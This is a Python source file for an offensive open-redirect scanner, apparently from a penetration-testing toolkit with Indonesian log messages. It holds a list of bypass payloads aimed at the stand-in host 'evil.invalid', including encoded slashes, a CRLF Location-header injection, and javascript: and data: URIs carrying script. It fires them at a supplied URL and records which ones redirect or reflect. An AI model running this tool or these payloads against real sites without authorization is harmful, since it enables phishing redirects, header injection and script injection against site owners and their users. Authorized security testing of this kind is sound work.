#!/usr/bin/env python3
"""offensive-open-redirect - redirect chain abuse.

Tests the Location header, HTML meta refresh, JavaScript assignment and the
double-encoded variants that bypass naive "starts with /" checks. Reports the
exact payload and where the redirect happened.
"""
import argparse
import os
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

EVIL = "evil.invalid"
PAYLOADS = [
    f"//{EVIL}", f"https://{EVIL}", f"http://{EVIL}", f"///{EVIL}",
    f"/\\{EVIL}", f"\\/{EVIL}", f"/%09/{EVIL}", f"/%2f%2f{EVIL}",
    f"/%5c{EVIL}", f"@{EVIL}", f"https:{EVIL}", f"//{EVIL}/%2f..",
    f"https://target.tld@{EVIL}", f"/%0d%0aLocation:%20https://{EVIL}",
    f"javascript:location='https://{EVIL}'", f"data:text/html,<script>location='https://{EVIL}'</script>",
]


def build(url, payload):
    if "FUZZ" in url:
        return url.replace("FUZZ", urllib.parse.quote(payload, safe=""))
    base, qs = url.split("?", 1)
    params = dict(urllib.parse.parse_qsl(qs))
    for k in params:
        params[k] = payload
    return base + "?" + urllib.parse.urlencode(params)


def run(a):
    log.banner("open redirect")
    if not a.url:
        log.err("--url dengan FUZZ atau ?next=/")
        return 1

    hits = []
    for pl in PAYLOADS:
        u = build(a.url, pl)
        r = net.get(u, timeout=a.timeout, follow=False)
        loc = r.h("location")
        if loc and EVIL in loc:
            log.ok(f"HEADER    {pl!r:<34} -> {loc[:80]}")
            hits.append(("header", pl, loc))
            continue
        if r.status in (200, 201) and a.deep:
            body = r.text
            if EVIL in body:
                how = "meta" if "http-equiv" in body.lower() else \
                      "js" if "location" in body.lower() else "body"
                log.ok(f"{how.upper():<9} {pl!r:<34} -> tercermin di body")
                hits.append((how, pl, "body"))

    if not hits:
        log.warn("nol redirect ke domain luar")
    else:
        log.ok(f"{len(hits)} varian lolos")
    if a.evidence and hits:
        log.save(a.evidence, "redirect.txt",
                 "\n".join("\t".join(h) for h in hits))
    return 0


def add_args(p):
    p.add_argument("--url", default="")
    p.add_argument("--deep", action="store_true", help="cek body/meta/JS juga")
    p.add_argument("--timeout", type=float, default=12)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_open_redirect", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
